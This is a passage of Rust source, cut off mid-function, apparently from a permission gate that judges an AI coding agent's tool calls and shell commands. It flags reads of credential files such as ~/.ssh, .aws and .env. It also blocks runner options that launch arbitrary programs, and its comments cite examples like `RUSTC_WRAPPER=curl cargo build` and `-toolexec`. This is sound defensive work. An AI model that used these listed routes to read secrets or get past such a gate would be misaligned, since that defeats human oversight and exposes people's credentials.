    (rooted && (names.is_empty() || (names.len() == 1 && names[0].ends_with(':'))))
        || home_names(names, rooted)
        || matches!(last, Some("users" | "home" | "appdata"))
        || (up == Some("appdata") && matches!(last, Some("local" | "roaming" | "locallow")))
}

/// Where a path a read names lands ([`resolve_in`], from `at`, the canonical folder its shell is in): `~` is this person's
/// home, and on Windows Git Bash's `/c/..` is `C:\..`. `None` when that cannot be told: a relative path with no folder
/// known, another user's `~name`, or what [`resolve_in`] cannot resolve.
fn resolve_read(p: &str, at: Option<&std::path::Path>) -> Option<std::path::PathBuf> {
    let home = || {
        ["HOME", "USERPROFILE"]
            .iter()
            .find_map(std::env::var_os)
            .map(|h| h.to_string_lossy().into_owned())
    };
    let mut p = match p.strip_prefix('~') {
        Some("") => home()?,
        Some(rest) if rest.starts_with(['/', '\\']) => format!("{}{rest}", home()?),
        Some(_) => return None,
        None => p.to_string(),
    };
    let b = p.as_bytes();
    if cfg!(windows)
        && b.len() >= 2
        && b[0] == b'/'
        && b[1].is_ascii_alphabetic()
        && (b.len() == 2 || b[2] == b'/')
    {
        p = format!("{}:/{}", b[1] as char, p.get(3..).unwrap_or_default());
    }
    let base = match at {
        Some(at) => at.to_path_buf(),
        // An absolute path needs no folder; a local root keeps another machine's share from being looked up.
        None if is_absolute_like(&p) => {
            std::path::PathBuf::from(if cfg!(windows) { "C:\\" } else { "/" })
        }
        None => return None,
    };
    resolve_in(&base, &p)
}

/// Whether a read's resolved target is the run's own: in its folder or its scratch folder, with no home folder from that
/// folder down to it (a chat opened on a home folder, or on a folder above one, does not own the keys in it).
fn own(r: &std::path::Path, place: Place) -> bool {
    [place.root, place.scratch]
        .into_iter()
        .flatten()
        .filter_map(|d| std::fs::canonicalize(d).ok())
        .any(|base| {
            r.starts_with(&base)
                && !r
                    .ancestors()
                    .take_while(|a| a.starts_with(&base))
                    .any(home_folder)
        })
}

/// Whether reading `p` reads a secret ([`SECRETS`], a `.env` file) that is not the run's own ([`own`]). `p` is a path as
/// a call names it: relative to `at` (the canonical folder its shell is in), with wildcards, or (`unknown`) after a
/// variable, so where it is cannot be told and it is judged by its names. A `walk` reads every file under it (`grep -r`,
/// the Grep tool), limited to the names `filters` match when it has them (`--include=.env`). The path as written and the
/// path it resolves to through links and junctions are both judged; a wildcard or a walk reaches a secret when its names
/// can ([`reaches`]).
fn secret_target(
    p: &str,
    unknown: bool,
    at: Option<&std::path::Path>,
    place: Place,
    how: How,
    walk: bool,
    filters: &[String],
) -> bool {
    let p = unverbatim(p);
    let raw: Vec<&str> = p.split(['/', '\\']).collect();
    let k = raw.iter().position(|c| wild(c)).unwrap_or(raw.len());
    let fixed = match raw[..k].join("/") {
        f if !f.is_empty() => f,
        _ if p.starts_with(['/', '\\']) => "/".into(),
        _ => ".".into(),
    };
    let resolved = (!unknown).then(|| resolve_read(&fixed, at)).flatten();
    if resolved.as_deref().is_some_and(|r| own(r, place)) {
        return false;
    }
    let (written, rooted) = path_names(&fixed);
    let mut tails = vec![path_names(&raw[k..].join("/")).0];
    if walk {
        let mut all = tails[0].clone();
        all.push("**".into());
        for f in filters {
            let mut t = all.clone();
            t.extend(path_names(f).0);
            tails.push(t);
        }
        tails.push(all);
    }
    let resolved_names = resolved
        .as_deref()
        .map(|r| path_names(&r.to_string_lossy()).0);
    let how = How {
        broad: unknown
            || broad(&written, rooted)
            || resolved.as_deref().is_some_and(|r| {
                broad(resolved_names.as_deref().unwrap_or_default(), true)
                    || homes().iter().any(|h| h.starts_with(r))
            }),
        ..how
    };
    tails.iter().any(|tail| {
        [Some(&written), resolved_names.as_ref()]
            .into_iter()
            .flatten()
            .any(|head| names_secret(&[head.as_slice(), tail].concat(), how))
    })
}

/// A POSIX word as brace expansion makes it several (`.{ssh,aws}` is `.ssh` and `.aws`), at most 64.
fn braces(t: &str) -> Vec<String> {
    let c: Vec<char> = t.chars().collect();
    for open in (0..c.len()).filter(|&i| c[i] == '{') {
        let (mut depth, mut cuts, mut close) = (0, vec![open], None);
        for (i, &x) in c.iter().enumerate().skip(open) {
            match x {
                '{' => depth += 1,
                '}' => {
                    depth -= 1;
                    if depth == 0 {
                        close = Some(i);
                        break;
                    }
                }
                ',' if depth == 1 => cuts.push(i),
                _ => {}
            }
        }
        let Some(close) = close.filter(|_| cuts.len() > 1) else {
            continue;
        };
        cuts.push(close);
        let (pre, post): (String, String) =
            (c[..open].iter().collect(), c[close + 1..].iter().collect());
        let mut out = vec![];
        for w in cuts.windows(2) {
            let alt: String = c[w[0] + 1..w[1]].iter().collect();
            for x in braces(&format!("{pre}{alt}{post}")) {
                if out.len() == 64 {
                    return out;
                }
                out.push(x);
            }
        }
        return out;
    }
    vec![t.to_string()]
}

/// What one command does with the paths it is given, for [`command_reads_secret`]: nothing (it prints them, or works on
/// what is piped to it), their names only (`ls`, `stat`, `Get-ChildItem`), or what is in the files (`cat`, `grep`, and any
/// command it does not know).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Reads {
    Nothing,
    Names,
    Files,
}

fn reads_of(name: &str, shell: Shell) -> Reads {
    if shell == Shell::PowerShell {
        match name {
            "write-output" | "write" | "echo" | "write-host" | "get-location" | "gl" | "pwd"
            | "start-sleep" | "sleep" | "get-date" | "split-path" | "join-path"
            | "select-object" | "select" | "measure-object" | "measure" | "sort-object"
            | "sort" | "format-table" | "ft" | "format-list" | "fl" | "format-wide" | "fw"
            | "out-string" | "out-null" | "out-host" | "oh" | "group-object" | "group"
            | "get-unique" | "gu" | "where-object" | "where" | "compare-object" | "compare"
            | "diff" | "get-command" | "gcm" | "set-content" | "add-content" | "out-file" => {
                return Reads::Nothing
            }
            "get-childitem" | "gci" | "ls" | "dir" | "test-path" | "resolve-path" | "rvpa"
            | "get-item" | "gi" | "get-itemproperty" | "gp" | "get-filehash" | "set-location"
            | "sl" | "chdir" | "cd" | "push-location" | "pushd" => return Reads::Names,
            _ => {}
        }
    }
    match name {
        "echo" | "printf" | "pwd" | "true" | "false" | "sleep" | "basename" | "dirname"
        | "which" | "where" | "tee" => Reads::Nothing,
        "ls" | "dir" | "vdir" | "find" | "du" | "stat" | "file" | "realpath" | "readlink"
        | "test" | "[" | "wc" | "md5sum" | "sha1sum" | "sha224sum" | "sha256sum" | "sha384sum"
        | "sha512sum" | "b2sum" | "cksum" | "cd" | "pushd" => Reads::Names,
        _ => Reads::Files,
    }
}

/// Whether a command reads every file under the folders it names: `rg`, `find`, `grep -r`, a recursive listing (`ls -R`,
/// PowerShell's `Get-ChildItem -Recurse` or `-Depth`, which count once their output is piped on).
fn walks(name: &str, args: &[Word], shell: Shell) -> bool {
    let a = || args.iter().map(|w| w.text.as_str());
    let short = |x: &str, f: &[char]| x.starts_with('-') && !x.starts_with("--") && x.contains(f);
    if shell == Shell::PowerShell && matches!(name, "get-childitem" | "gci" | "ls" | "dir") {
        return a().any(|x| {
            let o = x.split(':').next().unwrap_or(x).to_ascii_lowercase();
            (o.len() >= 2 && "-recurse".starts_with(&o))
                || (o.len() >= 3 && "-depth".starts_with(&o))
        });
    }
    match name {
        "rg" | "find" => true,
        "grep" | "egrep" | "fgrep" => {
            a().any(|x| {
                matches!(
                    x,
                    "--recursive" | "--dereference-recursive" | "--directories=recurse"
                ) || short(x, &['r', 'R'])
            }) || args
                .windows(2)
                .any(|p| p[0].text == "-d" && p[1].text == "recurse")
        }
        "ls" | "dir" | "vdir" => a().any(|x| x == "--recursive" || short(x, &['R'])),
        _ => false,
    }
}

/// The paths a word may name, as the shell passes them: a POSIX word's brace expansions, a PowerShell list's items; of
/// each, the value of an option (`--file=x`, PowerShell's `-Path:x`) or the word itself and the value it assigns
/// (`FOO=x`). An option with no value names none, nor does a URL but a `file://` one.
fn word_paths(text: &str, shell: Shell) -> Vec<String> {
    let items = match shell {
        Shell::Posix => braces(text),
        Shell::PowerShell => text.split(',').map(String::from).collect(),
    };
    let mut out = vec![];
    for x in items {
        // A URL names no file here, but a `file://` one does ([`file_url_path`]).
        if let Some(i) = x.find("://") {
            if x[..i].eq_ignore_ascii_case("file") {
                out.push(file_url_path(&x[i + 3..]));
            }
            continue;
        }
        if x.starts_with('-') {
            let sep: &[char] = if shell == Shell::PowerShell {
                &['=', ':']
            } else {
                &['=']
            };
            if let Some((_, v)) = x.split_once(sep) {
                out.push(v.to_string());
            }
            continue;
        }
        if let Some((_, v)) = x.split_once('=') {
            out.push(v.to_string());
        }
        out.push(x);
    }
    out
}

/// What a read reaches, for [`reads_secret`]: nothing secret, a file only a variable names (`"$CREDENTIALS_FILE"`, which
/// may be one: Auto asks, and only the rule for that exact command answers it), or a credential location.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
enum Found {
    Nothing,
    Unknown,
    Secret,
}

impl Found {
    fn of(secret: bool) -> Found {
        if secret {
            Found::Secret
        } else {
            Found::Nothing
        }
    }
}

/// What one word of a command reads ([`secret_target`]). A word whose value ends with a variable (`"$CREDENTIALS_FILE"`,
/// `$env:KUBECONFIG`) names a file nobody here can tell ([`Found::Unknown`], for a read of files); one with known names
/// after a variable (`$HOME/.ssh/id_rsa`) is judged by them.
fn word_reads_secret(
    w: &Word,
    shell: Shell,
    at: Option<&std::path::Path>,
    place: Place,
    how: How,
    walk: bool,
    filters: &[String],
) -> Found {
    // PowerShell's `$null` is known: nothing.
    if shell == Shell::PowerShell && w.text.eq_ignore_ascii_case("$null") {
        return Found::Nothing;
    }
    if w.dynamic {
        let mut after = w.text.get(w.dyn_at..).unwrap_or_default();
        // PowerShell's `$env:NAME`: the reader stops the variable at the `:`.
        if shell == Shell::PowerShell {
            if let Some(rest) = after.strip_prefix(':') {
                after = rest.trim_start_matches(|c: char| c.is_ascii_alphanumeric() || c == '_');
            }
        }
        if after.is_empty() {
            return if how.files {
                Found::Unknown
            } else {
                Found::Nothing
            };
        }
    }
    Found::of(
        word_paths(&w.text, shell)
            .iter()
            .any(|p| secret_target(p, w.dynamic, at, place, how, walk, filters)),
    )
}

/// What one command reads ([`secret_target`]): a path any of its words names (the variables it assigns before it
/// included), and the files its redirections read (`< f`). A command that prints its arguments reads none; a
/// lister reads names only, unless its output is `piped` on, and then also what a recursive listing reaches.
fn part_reads_secret(
    p: &Part,
    shell: Shell,
    place: Place,
    at: Option<&std::path::Path>,
    piped: bool,
) -> Found {
    let ps = shell == Shell::PowerShell;
    let files = How {
        files: true,
        broad: false,
        dots: ps,
    };
    let redirected = p
        .reads
        .iter()
        .map(|w| word_reads_secret(w, shell, at, place, files, false, &[]))
        .max()
        .unwrap_or(Found::Nothing);
    let (cmd, _) = command_start(&p.words, ps);
    let Some((head, args)) = cmd.split_first() else {
        return redirected;
    };
    let name = command_name(head, shell);
    let how = match reads_of(&name, shell) {
        Reads::Nothing => return redirected,
        Reads::Names if !piped => How {
            files: false,
            ..files
        },
        _ => files,
    };
    let walk = how.files && walks(&name, args, shell);
    // A search limits itself to names by a pattern among its words (`--include=.env`, `-g .env`, `-Filter .env`).
    let filters: Vec<String> = if walk {
        args.iter()
            .filter(|w| !w.dynamic)
            .flat_map(|w| word_paths(&w.text, shell))
            .filter(|x| !x.contains(['/', '\\']))
            .collect()
    } else {
        vec![]
    };
    let before = &p.words[..p.words.len() - cmd.len()];
    // A search with no folder named reads the one its shell is in.
    let here = Found::of(walk && secret_target(".", false, at, place, how, true, &filters));
    before
        .iter()
        .chain(args)
        .map(|w| word_reads_secret(w, shell, at, place, how, walk, &filters))
        .chain([redirected, here])
        .max()
        .unwrap_or(Found::Nothing)
}

/// What a script's commands (and the scripts inside them) read ([`part_reads_secret`]), each relative path taken from
/// where a `cd` before it went, else from `root`.
fn script_reads_secret(
    s: &Script,
    shell: Shell,
    place: Place,
    root: Option<&std::path::Path>,
) -> Found {
    let mut at = root.map(std::path::Path::to_path_buf);
    let mut found = Found::Nothing;
    for (i, p) in s.parts.iter().enumerate() {
        let piped = s.parts.get(i + 1).is_some_and(|n| n.piped);
        found = found.max(part_reads_secret(p, shell, place, at.as_deref(), piped));
        if found == Found::Secret {
            return found;
        }
        if let Some((name, args)) = command_start(&p.words, shell == Shell::PowerShell)
            .0
            .split_first()
        {
            let a: Vec<&str> = args.iter().map(|w| w.text.as_str()).collect();
            if let (true, Some(dir)) = (is_cd(&command_name(name, shell), shell), cd_arg(&a, shell))
            {
                at = resolve_read(dir, at.as_deref());
            }
        }
    }
    s.inner
        .iter()
        .map(|x| script_reads_secret(x, shell, place, root))
        .fold(found, Found::max)
}

/// What a shell command reads: any command the shell would run for it ([`commands`]), as [`script_reads_secret`] judges
/// it. A script the reader cannot read reads a secret when any of its words names one.
fn command_reads_secret(cmd: &str, shell: Shell, place: Place) -> Found {
    let Some(script) = commands(cmd, shell, 0) else {
        let names = How {
            files: false,
            broad: false,
            dots: true,
        };
        return Found::of(
            cmd.split(|c: char| c.is_whitespace() || "'\"`;|&()<>,=".contains(c))
                .any(|w| !w.is_empty() && names_secret(&path_names(w).0, names)),
        );
    };
    let root = place.root.and_then(|r| std::fs::canonicalize(r).ok());
    script_reads_secret(&script, shell, place, root.as_deref())
}

/// Whether a call reads a credential location that is not the run's own ([`secret_target`]): the Read and NotebookRead
/// tools' file, the LS tool's folder and the Glob tool's pattern (names only), what the Grep tool searches (every file
/// under its path, limited by its `glob`), and a shell command's reads ([`command_reads_secret`]).
fn reads_secret(tool: &str, input: &Value, place: Place) -> Found {
    let root = place.root.and_then(|r| std::fs::canonicalize(r).ok());
    let at = root.as_deref();
    let text = |k: &str| input.get(k).and_then(Value::as_str);
    let files = How {
        files: true,
        broad: false,
        dots: true,
    };
    let names = How {
        files: false,
        ..files
    };
    let secret = match tool {
        "Read" | "NotebookRead" => ["file_path", "path", "notebook_path"]
            .iter()
            .filter_map(|k| text(k))
            .any(|p| secret_target(p, false, at, place, files, false, &[])),
        "LS" => text("path").is_some_and(|p| secret_target(p, false, at, place, names, false, &[])),
        "Glob" => {
            let pattern = text("pattern").unwrap_or("*");
            let full = match text("path") {
                Some(base) if !is_absolute_like(pattern) && !pattern.starts_with('~') => {
                    format!("{base}/{pattern}")
                }
                _ => pattern.to_string(),
            };
            braces(&full)
                .iter()
                .any(|p| secret_target(p, false, at, place, names, false, &[]))
        }
        "Grep" => {
            let filters: Vec<String> = text("glob").map(braces).unwrap_or_default();
            secret_target(
                text("path").unwrap_or("."),
                false,
                at,
                place,
                files,
                true,
                &filters,
            )
        }
        _ => {
            let cmd = command_text(input);
            return if cmd.is_empty() {
                Found::Nothing
            } else {
                command_reads_secret(cmd, Shell::of(tool), place)
            };
        }
    };
    Found::of(secret)
}

/// Whether one command of a script only reads and prints, or runs the project's own tests or build in the run's folder,
/// or copies files of the run's folder into its CLI's own scratch folder ([`copies_into_scratch`]).
fn reads_or_runs_tests(words: &[Word], shell: Shell, place: Place) -> bool {
    // An empty command (after a trailing `;`) runs nothing.
    let Some((name, args)) = words.split_first() else {
        return true;
    };
    if name.dynamic {
        return false;
    }
    let exe = name.text.to_ascii_lowercase().ends_with(".exe");
    let name = command_name(name, shell);
    let a: Vec<&str> = args.iter().map(|w| w.text.as_str()).collect();
    // Commands whose options can write, run or delete take only arguments known here.
    let known = !args.iter().any(|w| w.dynamic);
    // Every argument of a runner, and the value of every `--option=value`, stays in the run's folder.
    let inside = |from: usize| {
        known
            && a.get(from..).unwrap_or_default().iter().all(|x| {
                let v = match x.split_once('=') {
                    Some((k, v)) if k.starts_with('-') => v,
                    _ => x,
                };
                path_inside(v, place)
            })
    };
    // The project's own server: its arguments stay in the folder and keep it on loopback.
    let serves =
        |from: usize| inside(from) && listens_on_loopback(a.get(from..).unwrap_or_default());
    if shell == Shell::PowerShell {
        match name.as_str() {
            // Cmdlets (and their aliases) that only read, list, measure, format or print. None of them writes a file or
            // runs a command; a script block or calculated property they could take is not followed ([`shell_parts`]).
            "get-content" | "gc" | "cat" | "type" | "get-childitem" | "gci" | "ls" | "dir"
            | "select-object" | "select" | "measure-object" | "measure" | "select-string"
            | "sls" | "out-string" | "out-null" | "out-host" | "oh" | "format-table" | "ft"
            | "format-list" | "fl" | "format-wide" | "fw" | "format-hex" | "fhx"
            | "write-output" | "write" | "echo" | "write-host" | "get-location" | "gl" | "pwd"
            | "test-path" | "resolve-path" | "rvpa" | "split-path" | "join-path" | "get-item"
            | "gi" | "get-itemproperty" | "gp" | "get-filehash" | "sort-object" | "sort"
            | "compare-object" | "compare" | "diff" | "get-unique" | "gu" | "group-object"
            | "group" | "get-command" | "gcm" | "get-date" | "where-object" | "where"
            | "start-sleep" => return true,
            "set-location" | "sl" | "chdir" | "cd" | "push-location" | "pushd" => {
                return changes_dir_inside(&a, known, shell, place)
            }
            "invoke-webrequest" | "iwr" => return known && iwr_fetches_loopback(&a, true),
            "invoke-restmethod" | "irm" => return known && iwr_fetches_loopback(&a, false),
            // Windows PowerShell's `curl` and `wget` are `Invoke-WebRequest`, PowerShell 7's are the programs, and no
            // check reads the same under both (the cmdlet needs `-UseBasicParsing`, which the programs do not take), so
            // they ask. `curl.exe` and `wget.exe` are always the programs.
            "curl" | "wget" if !exe => return false,
            _ => {}
        }
    }
    let runner = test_or_build(&name, &a);
    match name.as_str() {
        "ls" | "dir" | "vdir" | "pwd" | "echo" | "printf" | "cat" | "tac" | "nl" | "type"
        | "head" | "tail" | "wc" | "grep" | "egrep" | "fgrep" | "stat" | "du" | "basename"
        | "dirname" | "realpath" | "readlink" | "which" | "where" | "cut" | "tr" | "diff"
        | "cmp" | "comm" | "true" | "false" | "test" | "[" => true,
        // Waits, as an app run does for its server to come up before it checks it.
        "sleep" => true,
        // A bare `date MMDDhhmm` also sets the clock, so only a format or a display flag stays safe; `jq` only filters JSON.
        "date" => a
            .iter()
            .all(|x| x.starts_with('+') || matches!(*x, "-u" | "-R" | "--utc" | "--rfc-email")),
        "jq" => true,
        // The version of a toolchain the project already uses. Only these print on a bare `version`: `yarn version`
        // and `pnpm version` bump package.json, `rustc version` compiles a file named version.
        "rustc" | "cargo" | "npm" | "pnpm" | "yarn" | "go"
            if matches!(a[..], ["--version" | "-V"])
                || (a[..] == ["version"] && matches!(name.as_str(), "cargo" | "npm" | "go")) =>
        {
            true
        }
        // An HTTP check of this machine's own server ([`fetches_loopback`]).
        "curl" | "wget" => known && fetches_loopback(&name, &a),
        // Byte dumps and checksums: they print and write nothing.
        "od" | "hexdump" | "strings" | "md5sum" | "sha1sum" | "sha224sum" | "sha256sum"
        | "sha384sum" | "sha512sum" | "b2sum" | "cksum" => true,
        // `-C` compiles a magic file, written next to it.
        "file" => known && !a.iter().any(|x| *x == "-C" || x.starts_with("--compile")),
        // A second file name is where `xxd` writes (the dump, or with `-r` the bytes).
        "xxd" => known && xxd_prints(&a),
        "find" => {
            const RUNS_OR_WRITES: &[&str] = &[
                "-exec", "-execdir", "-ok", "-okdir", "-delete", "-fprint", "-fprint0", "-fprintf",
                "-fls",
            ];
            known && !a.iter().any(|x| RUNS_OR_WRITES.contains(x))
        }
        // `--pre` runs a command on every file searched.
        "rg" => known && !a.iter().any(|x| x.starts_with("--pre")),
        // `-o` writes the sorted lines to a file, `--compress-program` runs one.
        "sort" => {
            known
                && !a.iter().any(|x| {
                    x.starts_with("--o")
                        || x.starts_with("--compress")
                        || (x.starts_with('-') && !x.starts_with("--") && x.contains('o'))
                })
        }
        // A second file name is where `uniq` writes.
        "uniq" => known && a.iter().filter(|x| !x.starts_with('-')).count() <= 1,
        "git" => known && git_reads(&a),
        "cd" | "pushd" => changes_dir_inside(&a, known, shell, place),
        "cp" => known && copies_into_scratch(&a, place),
        "cargo" | "go" | "npm" | "pnpm" | "yarn" if runner_runs_a_program(&name, &a) => false,
        _ if runner.is_some() => runner.is_some_and(inside),
        "npm" | "pnpm" | "yarn" => match a.first() {
            Some(&"run") => match a.get(1) {
                Some(s) if SERVES.contains(s) => serves(2),
                _ => false,
            },
            // The project's own server (`npm start`, `pnpm dev`): its script runs in the folder as its tests do.
            Some(&"start") => serves(1),
            Some(s) if name != "npm" && SERVES.contains(s) => serves(1),
            _ => false,
        },
        "npx" => inside(0) && npx_serves(&a, place),
        // An inline script (`-c <code>`, `node -e <code>`, or `-` reading it from a here-document) is code the agent wrote,
        // as a file it writes and runs (`python <file>`) is, and a shell write lets it do exactly that in two steps
        // ([`script_class`]). So it runs, but only in a run whose folder is known, where the shell is (the run's folder,
        // or one a `cd` before it in the command went to, which must itself be inside), with every argument after the
        // code in the folder and nothing before it but the flag: `python -X dev -c`, `node --inspect -e` still ask.
        "python" | "python3" | "py" => match a.first() {
            Some(&("--version" | "-V")) => a.len() == 1,
            Some(&"-m") => match a.get(1) {
                Some(&"http.server") => known && http_server_stays_local(&a[2..], place),
                _ => false,
            },
            Some(&"-c") => place.root.is_some() && a.len() > 1 && inside(2),
            Some(&"-") => place.root.is_some() && inside(1),
            Some(f) => !f.starts_with('-') && inside(0),
            None => false,
        },
        "node" => match a.first() {
            Some(&("--version" | "-v")) => a.len() == 1,
            Some(&("-e" | "--eval" | "-p" | "--print")) => {
                place.root.is_some() && a.len() > 1 && inside(2)
            }
            Some(&"-") => place.root.is_some() && inside(1),
            Some(f) => !f.starts_with('-') && inside(0),
            None => false,
        },
        _ => false,
    }
}

/// The project's own test or build runner (`cargo test`, `npm test`, `pnpm build`, `pytest`, `python -m unittest`,
/// `node --test`, `go vet`): the index of its first argument that must stay in the run's folder. Auto runs it there
/// ([`reads_or_runs_tests`]); the completion gate counts it as a check ([`is_project_check`]).
fn test_or_build(name: &str, a: &[&str]) -> Option<usize> {
    match (name, a.first().copied(), a.get(1).copied()) {
        ("cargo", Some("test" | "check" | "build" | "clippy"), _) => Some(1),
        ("go", Some("test" | "build" | "vet"), _) => Some(1),
        ("npm" | "pnpm" | "yarn", Some("test"), _) => Some(1),
        ("pnpm" | "yarn", Some("build"), _) => Some(1),
        ("npm" | "pnpm" | "yarn", Some("run"), Some("test" | "build")) => Some(2),
        ("pytest", ..) => Some(0),
        ("python" | "python3" | "py", Some("-m"), Some("pytest" | "unittest")) => Some(2),
        ("node", Some("--test"), _) => Some(1),
        _ => None,
    }
}

/// Whether a command the agent ran is a check of its change: some part of it is the project's own test or build runner
/// as Auto lets it run ([`test_or_build`], [`reads_or_runs_tests`]), read as a POSIX shell or PowerShell reads it.
/// `cd app && npm test | tail -5` is one; `echo npm test`, `npm test --prefix ../other` and `cargo test --config x` are not.
pub fn is_project_check(command: &str) -> bool {
    [Shell::Posix, Shell::PowerShell].into_iter().any(|shell| {
        shell_parts(command, shell).is_some_and(|parts| {
            parts.iter().any(|p| {
                p.words.split_first().is_some_and(|(name, args)| {
                    let a: Vec<&str> = args.iter().map(|w| w.text.as_str()).collect();
                    !name.dynamic
                        && test_or_build(&command_name(name, shell), &a).is_some()
                        && reads_or_runs_tests(&p.words, shell, Place::default())
                })
            })
        })
    })
}

/// Whether a project runner Auto lets through ([`reads_or_runs_tests`]) is given an option that names a program for it to
/// run, with no file of the agent's needed (ticket 39, N3). Documented options only:
/// * cargo: `--config`, whether inline (`build.rustc-wrapper`, `build.rustc`, `target.<triple>.linker` or `.runner`,
///   `host.linker`) or a file, which can set any of those; so every `--config` asks.
/// * go: `-exec` (`go test`, `go run`), `-toolexec` (every build command), `-vettool` (`go vet`), and the linker's
///   `-extld` and `-extar` passed through `-ldflags`.
/// * npm, pnpm, yarn: `--script-shell` (the program a script runs in) and `--node-options` (Node's options for the
///   script, so `--require` or `--import` of a `data:` URL), with `_` for `-` and npm's abbreviations (`--script-sh`).
///
/// An environment variable before the runner (`RUSTC_WRAPPER=curl cargo build`, `GOFLAGS=-toolexec=..`,
/// `npm_config_script_shell=..`) asks already: the command's name is then the assignment.
fn runner_runs_a_program(name: &str, a: &[&str]) -> bool {
    // An option's name without its dashes or value: cargo's `--config=x` is `config`, go's `-exec` and `--exec` `exec`.
    let opts = || {
        a.iter().filter_map(|x| {
            let x = x.strip_prefix('-')?;
            let x = x.strip_prefix('-').unwrap_or(x);
            Some(x.split('=').next().unwrap_or_default().to_ascii_lowercase())
        })
    };
    match name {
        "cargo" => opts().any(|o| o == "config"),
        "go" => {
            opts().any(|o| matches!(o.as_str(), "exec" | "toolexec" | "vettool"))
                || a.iter()
                    .any(|x| x.contains("-extld") || x.contains("-extar"))
        }
        "npm" | "pnpm" | "yarn" => opts().any(|o| {
            let o = o.replace('_', "-");
            ["script-shell", "node-options"]
                .iter()
                .any(|n| o.contains(n) || (o.len() >= 3 && n.starts_with(&o)))
        }),
        _ => false,
    }
}

/// A `cd` (PowerShell's `Set-Location`, also as `-Path <dir>` or `-LiteralPath <dir>`) to one folder in the run's folder.
/// An option is never taken for the folder: `cd -P` and `cd -L` go home, `cd -` to the last folder, `pushd +1` to another
/// on the stack, and PowerShell's `-Path:<dir>` names its folder inside the option. In PowerShell a `:` anywhere but after
/// a drive letter names a provider (`Env:`, `FileSystem::C:\x`), never a folder in the run's.
fn changes_dir_inside(a: &[&str], known: bool, shell: Shell, place: Place) -> bool {
    let Some(dir) = cd_arg(a, shell) else {
        return false;
    };
    let provider =
        shell == Shell::PowerShell && dir.char_indices().any(|(i, c)| c == ':' && i != 1);
    known && !provider && !dir.starts_with(['-', '+']) && path_inside(dir, place)
}

/// The folder a `cd`'s arguments name: the one argument, or PowerShell's `-Path <dir>` or `-LiteralPath <dir>`.
fn cd_arg<'a>(a: &[&'a str], shell: Shell) -> Option<&'a str> {
    match a {
        [d] => Some(d),
        [flag, d]
            if shell == Shell::PowerShell
                && matches!(
                    flag.to_ascii_lowercase().as_str(),
                    "-path" | "-literalpath" | "-lp"
                ) =>
        {
            Some(d)
        }
        _ => None,
    }
}

/// Whether `xxd` (its arguments) prints: at most one file name, past the values its options take.
fn xxd_prints(a: &[&str]) -> bool {
    const TAKES_VALUE: &[&str] = &[
        "-c",
        "-cols",
        "-g",
        "-groupsize",
        "-l",
        "-len",
        "-o",
        "-offset",
        "-s",
        "-seek",
        "-n",
        "-name",
        "-R",
    ];
    let (mut files, mut i) = (0, 0);
    while let Some(x) = a.get(i) {
        if TAKES_VALUE.contains(x) {
            i += 2;
            continue;
        }
        if !x.starts_with('-') || *x == "-" {
            files += 1;
        }
        i += 1;
    }
    files <= 1
}

/// A `cp` of files in the run's folder into the folder the run's agent CLI keeps its own scratch files in
/// ([`ApprovalHub::set_run_scratch`]; Claude Code keeps an original there to compare against). Nothing of the person's is
/// there, so it is not an edit outside the folder. Fails closed: no scratch folder known, a source outside the run's
/// folder ([`path_inside`]), a destination that is not an absolute path resolving into the scratch folder through the file
/// system's links ([`resolve_in`]), or any option but `-r`, `-R` and `-p` (`-l` and `-s` link, `-f` removes, `-t` moves
/// the destination).
fn copies_into_scratch(a: &[&str], place: Place) -> bool {
    let Some(scratch) = place.scratch else {
        return false;
    };
    let mut paths = vec![];
    for x in a {
        match *x {
            "-r" | "-R" | "-p" => {}
            x if x.starts_with('-') => return false,
            x => paths.push(x),
        }
    }
    let Some((dest, sources)) = paths.split_last() else {
        return false;
    };
    if sources.is_empty() || !sources.iter().all(|s| path_inside(s, place)) {
        return false;
    }
    if !std::path::Path::new(dest).is_absolute() {
        return false;
    }
    let Ok(scratch) = std::fs::canonicalize(scratch) else {
        return false;
    };
    resolve_in(&scratch, dest).is_some_and(|full| full.starts_with(&scratch))
}

/// Whether a `git` command (its arguments) only reads: status, diffs, logs, blame, file lists, branch and remote lists.
fn git_reads(a: &[&str]) -> bool {
    let mut i = 0;
    loop {
        match a.get(i) {
            Some(&("--no-pager" | "--no-optional-locks")) => i += 1,
            Some(&"-C") => i += 2,
            _ => break,
        }
    }
    let rest = a.get(i + 1..).unwrap_or_default();
    // `--output` writes the diff or log to a file.
    let no_file = !rest.iter().any(|x| x.starts_with("--output"));
    match a.get(i) {
        Some(
            &("status" | "diff" | "log" | "show" | "blame" | "ls-files" | "rev-parse" | "describe"),
        ) => no_file,
        // `-O` opens the matches in a pager it runs.
        Some(&"grep") => {
            no_file
                && !rest
                    .iter()
                    .any(|x| *x == "-O" || x.starts_with("--open-files"))
        }
        Some(&"branch") => rest.iter().all(|x| {
            matches!(
                *x,
                "-a" | "--all"
                    | "-r"
                    | "--remotes"
                    | "-v"
                    | "-vv"
                    | "--verbose"
                    | "-l"
                    | "--list"
                    | "--show-current"
                    | "--no-color"
            )
        }),
        Some(&"remote") => rest.iter().all(|x| matches!(*x, "-v" | "--verbose")),
        _ => false,
    }
}

/// The scripts that start a project's own local server: `npm start`, `npm run dev`, `pnpm dev`, `yarn preview`.
const SERVES: &[&str] = &["start", "dev", "serve", "preview"];

/// Whether `h` names this machine's loopback: `localhost`, `127.0.0.1` or `::1` (`[::1]` in a URL).
fn loopback_host(h: &str) -> bool {
    h.eq_ignore_ascii_case("localhost") || matches!(h, "127.0.0.1" | "::1" | "[::1]")
}

/// Whether `u` is a web address on this machine's loopback ([`loopback_host`]): `http` or `https` (or no scheme, which curl
/// and wget read as `http`), a port from 1 to 65535 if any, then any path. A user name (`localhost@elsewhere`), a
/// backslash, white space and curl's globbing (`{a,b}`, `[1-2]`) could send it somewhere else, so none is allowed.
fn loopback_url(u: &str) -> bool {
    let rest = match u.split_once("://") {
        Some((scheme, rest))
            if scheme.eq_ignore_ascii_case("http") || scheme.eq_ignore_ascii_case("https") =>
        {
            rest
        }
        Some(_) => return false,
        None => u,
    };
    if rest
        .chars()
        .any(|c| matches!(c, '@' | '{' | '}' | '\\') || c.is_whitespace() || c.is_control())
    {
        return false;
    }
    let (authority, path) = rest.split_at(rest.find(['/', '?', '#']).unwrap_or(rest.len()));
    let (host, port) = match authority.strip_prefix("[::1]") {
        Some(port) => ("[::1]", port),
        None => authority.split_at(authority.find(':').unwrap_or(authority.len())),
    };
    let port_ok = match port.strip_prefix(':') {
        Some(p) => {
